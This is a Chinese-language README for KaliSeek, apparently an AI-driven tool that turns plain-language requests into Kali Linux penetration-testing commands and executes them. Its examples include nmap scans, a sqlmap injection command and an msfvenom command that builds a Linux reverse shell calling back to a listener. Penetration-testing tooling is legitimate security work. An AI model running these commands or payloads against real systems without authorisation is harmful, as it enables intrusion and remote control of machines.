# KaliSeek - AI智能渗透测试助手

该项目在kali linux 2中安装使用

## 🚀 项目简介
KaliSeek 是一个基于AI的智能命令行工具，能够将自然语言描述转换为具体的渗透测试命令。即使你不熟悉复杂的命令行参数，也能轻松执行专业的安全测试。

## ✨ 核心功能
- **自然语言转命令**：用中文描述你的需求，自动生成对应的渗透测试命令
- **智能安全防护**：内置安全检查，防止危险操作
- **AI实时解释**：对命令执行结果进行智能分析和解释
- **渗透测试专用**：针对Kali Linux和安全测试场景优化
- **彩色交互界面**：直观的彩色输出和状态显示

## ⚡ 快速开始

### 安装
```bash
# 克隆项目
https://github.com/lihuafeng1999/kaliseek.git
cd KaliSeek



# 设置API密钥
在config.py中填写你的deepseek的api密钥
export DEEPSEEK_API_KEY='你的API密钥'
```

### 使用方法
```bash
# 启动程序
python3 main.py

# 直接输入你的需求
🔍 >>> 扫描192.168.1.1的开放端口
🔍 >>> 检测当前网络中的主机
🔍 >>> 生成一个反向Shell载荷
```

### 命令行参数
```bash
python3 main.py --help

--no-color      禁用彩色输出
--simple        简单模式
--no-explain    跳过AI解释
--dry-run       只生成命令不执行
--safe-mode     安全模式 (strict/moderate/permissive/pentest)
--auto-sudo     自动为需要权限的命令添加sudo
```

## 🎯 示例展示

### 基础扫描
```
输入: 扫描192.168.1.1的常用端口
输出: nmap -sV -p 1-1024 192.168.1.1
解释: 🔹 检测到SSH、HTTP、HTTPS服务
      🔹 建议检查服务版本安全性
```

### 漏洞检测
```
输入: 检查网站SQL注入漏洞
输出: sqlmap -u "http://target.com/page?id=1" --batch
解释: ✅ 发现可注入参数
      💡 建议进一步利用或修复
```

### 载荷生成
```
输入: 生成一个Linux反向Shell
输出: msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f elf -o shell.elf
解释: 🔹 生成64位Linux反向Shell
      🔹 监听端口4444，连接地址192.168.1.100
```

## 🛡️ 安全特性
- **命令白名单/黑名单**：防止执行危险命令
- **权限自动检测**：智能提示sudo使用
- **输出内容过滤**：避免敏感信息泄露
- **四种安全模式**：从严格到渗透测试模式

## 🏗️ 项目结构
```
KaliSeek/
├── main.py              # 主程序入口
├── config.py           # 配置文件
├── api_client.py      # DeepSeek API客户端
├── safety_check.py    # 安全检查模块
├── command_handler.py # 命令执行处理器
├── requirements.txt   # Python依赖
└── README.md         # 说明文档
```

## 🤝 贡献指南
欢迎提交Issue和Pull Request！请确保：
1. 代码符合PEP8规范
2. 添加适当的注释
3. 更新相关文档
4. 通过基本测试

## ⚠️ 免责声明
**仅用于合法的安全测试和教育目的**

使用本工具需遵守以下原则：
- 仅在授权范围内进行测试
- 遵守当地法律法规
- 不用于非法入侵或破坏
- 尊重他人隐私和权利

开发者不对任何滥用行为负责。

## 📞 联系方式
- **开发者**: 邪灵
- **邮箱**: lihuafeng1999@163.com
- **GitHub**: [你的GitHub链接]

## 📄 许可证
MIT License - 详见 [LICENSE](LICENSE) 文件

---

**🚀 一句话描述，AI为你执行专业渗透测试！**
